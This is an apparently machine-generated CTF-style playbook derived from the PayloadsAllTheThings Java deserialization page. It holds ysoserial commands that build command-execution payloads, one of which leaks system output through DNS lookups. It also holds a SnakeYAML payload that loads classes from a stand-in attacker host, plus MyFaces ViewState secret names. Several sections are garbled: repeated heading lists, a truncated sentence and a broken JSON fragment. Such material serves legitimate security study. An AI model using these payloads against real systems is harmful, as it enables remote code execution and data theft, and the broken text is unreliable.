# Java Deserialization

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EDB3600E30695A76`
> Repository: swisskyrepo/PayloadsAllTheThings
> Original path: Insecure Deserialization/Java.md
> Source: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/Insecure%20Deserialization/Java.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Detection Tools Ysoserial Burp extensions using ysoserial Alternative Tooling YAML Deserialization ViewState References

## Concept

Detection Tools Ysoserial Burp extensions using ysoserial Alternative Tooling YAML Deserialization ViewState References

## Objective

Reproduce the documented solution for Java Deserialization and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Ysoserial
- JSON Deserialization
- YAML Deserialization
- Encryption

## Tools

burpsuite, python, nslookup

## Phases

### analysis: Ysoserial

frohoff/ysoserial : A proof-of-concept tool for generating payloads that exploit unsafe Java object deserialization. List of payloads included in ysoserial:

```java
java -jar ysoserial.jar CommonsCollections1 calc.exe > commonpayload.bin
java -jar ysoserial.jar Groovy1 calc.exe > groovypayload.bin
java -jar ysoserial.jar Groovy1 'ping 127.0.0.1' > payload.bin
java -jar ysoserial.jar Jdk7u21 bash -c 'nslookup `uname`.[redacted]' | gzip | base64
```

### analysis: JSON Deserialization

Multiple libraries can be used to handle JSON in Java. json-io Jackson Fastjson Genson Flexjson Jodd Jackson: Jackson is a popular Java library used for working with JSON (JavaScript Object Notation) data. Jackson-databind supports Polymorphic Type Handling (PTH), formerly known as "Polymorphic Deserialization", which is disabled by default. To determine if the backend is using Jackson, the most common technique is to send an invalid JSON and inspect the error message. Look for references to eit

```java
Validation failed: Unhandled Java exception: com.fasterxml.jackson.databind.exc.MismatchedInputException: Unexpected token (START_OBJECT), expected START_ARRAY: need JSON Array to contain As.WRAPPER_ARRAY type information for class java.lang.Object
```

**Expected:** outputProperties": {} } ] } CVE-2017-17485 { "param": [ "org.

### analysis: YAML Deserialization

SnakeYAML jYAML YamlBeans SnakeYAML: SnakeYAML is a popular Java-based library used for parsing and emitting YAML (YAML Ain't Markup Language) data. It provides an easy-to-use API for working with YAML, a human-readable data serialization standard commonly used for configuration files and data exchange.

Documented artifact:
!!javax.script.ScriptEngineManager [
  !!java.net.URLClassLoader [[
    !!java.net.URL ["http://attacker-ip/"]
  ]]
]

### analysis: Encryption

By default MyFaces uses DES as encryption algorithm and HMAC-SHA1 to authenticate the ViewState. It is possible and recommended to configure more recent algorithms like AES and HMAC-SHA256. Supported encryption methods are BlowFish, 3DES, AES and are defined by a context parameter. The value of these parameters and their secrets can be found inside these XML clauses. Common secrets from the documentation. Encryption: Data -> encrypt -> hmac_sha1_sign -> b64_encode -> url_encode -> ViewState Decr

Documented artifact:
org.apache.myfaces.MAC_ALGORITHM   
org.apache.myfaces.SECRET   
org.apache.myfaces.MAC_SECRET

## Source

- Repository: `swisskyrepo/PayloadsAllTheThings`
- Path: `Insecure Deserialization/Java.md`
- Commit: `08ea40e77db3f42ef8f20c65196f3936a19b6c86`
- URL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/Insecure%20Deserialization/Java.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
